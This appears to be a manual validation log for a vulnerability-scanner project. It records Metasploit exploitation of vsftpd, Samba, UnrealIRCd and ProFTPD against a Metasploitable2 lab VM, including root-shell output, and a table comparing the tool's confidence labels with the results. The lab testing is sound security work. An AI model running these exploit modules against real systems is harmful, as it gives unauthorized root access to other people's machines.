# Manual Validation Log

Automated tests (`tests/`) cover the tool's internal logic using mocked
data and a fixed mock scan, and run in CI with no network access. They
cannot prove that a flagged vulnerability is *actually* exploitable on a
*real* target — only manual testing against a live machine can do that.

This log records that manual validation, performed against a real
**Metasploitable2** VM (target `192.168.56.101`) from a Kali attacker
machine, using Metasploit and raw netcat/FTP sessions.

## Scan summary

A full pipeline run (`scanner.py` → `enricher.py` → `incident_matcher.py`
→ `attack_paths.py` → `report_generator.py`) against the live VM found:

- 23 open ports
- 14 CRITICAL, 3 HIGH severity findings
- 5 CVEs cross-referenced against the CISA KEV (actively-exploited) catalog
- 10 real-world incidents matched
- 4 attack chains detected (1 CONFIRMED, 3 UNCONFIRMED/possible)

## Chain-by-chain manual exploitation

### CHAIN-002 — vsftpd 2.3.4 Backdoor (tool confidence: CONFIRMED)

```
msf exploit(unix/ftp/vsftpd_234_backdoor) > run
[+] 192.168.56.101:21 - Backdoor has been spawned!
[*] Meterpreter session 1 opened
meterpreter > shell
# id
uid=0(root) gid=0(root)
```
**Result: confirmed.** Full unauthenticated root access.

### CHAIN-003 — Samba usermap_script RCE (tool confidence: UNCONFIRMED — possible match)

Nmap reported Samba's version as a range (`3.X - 4.X`), so the tool
could not confirm the exact vulnerable version and correctly labeled
this a possible rather than certain finding.

```
msf exploit(multi/samba/usermap_script) > run
[*] Command shell session 1 opened
$ id
uid=0(root) gid=0(root)
```
**Result: confirmed real, despite "unconfirmed" label.** The tool's
caution here was justified — Nmap genuinely couldn't pin the version —
but the vulnerability was real.

### CHAIN-004 — UnrealIRCd 3.2.8.1 Backdoor (tool confidence: UNCONFIRMED — possible match)

Nmap reported the UnrealIRCd version as `Unknown`.

```
msf exploit(unix/irc/unreal_ircd_3281_backdoor) > run
[*] Meterpreter session 1 opened
meterpreter > shell
# id
uid=0(root)
```
**Result: confirmed real.** Same pattern as CHAIN-003 — real
vulnerability, correctly flagged as unconfirmed due to missing version
data, not a false positive.

### CHAIN-001 — ProFTPD mod_copy chain (tool confidence: UNCONFIRMED — possible match)

```
msf exploit(unix/ftp/proftpd_modcopy_exec) > run
[-] Exploit aborted due to failure: unknown: Failure copying from /proc/self/cmdline
```

Manually verified why: connected directly to the FTP service and
queried its feature list.

```
$ ftp 192.168.56.101 2121
ftp> quote FEAT
211-Features:
 MDTM
 REST STREAM
 SIZE
211 End
```

No `mod_copy`-related command (`MFMT`, `SITE CPFR`/`SITE CPTO`) is
advertised — the module required by CVE-2015-3306 is not loaded on
this ProFTPD build, even though the product and version matched.

**Result: not exploitable on this target.** Correctly left unconfirmed
by the tool rather than falsely reported as a working chain.

## Summary

| Chain | Tool's label | Manual result |
|---|---|---|
| CHAIN-002 (vsftpd) | CONFIRMED | ✅ Root shell |
| CHAIN-003 (Samba) | UNCONFIRMED (possible) | ✅ Root shell |
| CHAIN-004 (UnrealIRCd) | UNCONFIRMED (possible) | ✅ Root shell |
| CHAIN-001 (ProFTPD) | UNCONFIRMED (possible) | ❌ Not exploitable (verified via `FEAT`) |

**Conclusion:** across all four chains the tool flagged, its confidence
labeling tracked reality correctly in every case — it never claimed
certainty it didn't have, and three of its four flagged findings gave
real, working root access when tested by hand.

## Bugs found and fixed during this validation

Two logic bugs were found during this manual testing process and fixed,
then locked in with regression tests (see `TRACEABILITY.md`):

1. **Samba version-range false negative** — a product reported by Nmap
   as a version range (`"3.X - 4.X"`) was initially treated as a
   confident non-match ("looks patched"), causing CHAIN-003 to be
   silently dropped even though the real target was vulnerable. Fixed
   by treating a range as *unknown*, not a confident mismatch.
2. **WannaCry/Samba false positive** — the incident dataset initially
   listed Linux Samba as a product match for WannaCry/EternalBlue,
   which is Windows-only. Fixed by removing that cross-platform
   mismatch from `incident_dataset.json`.
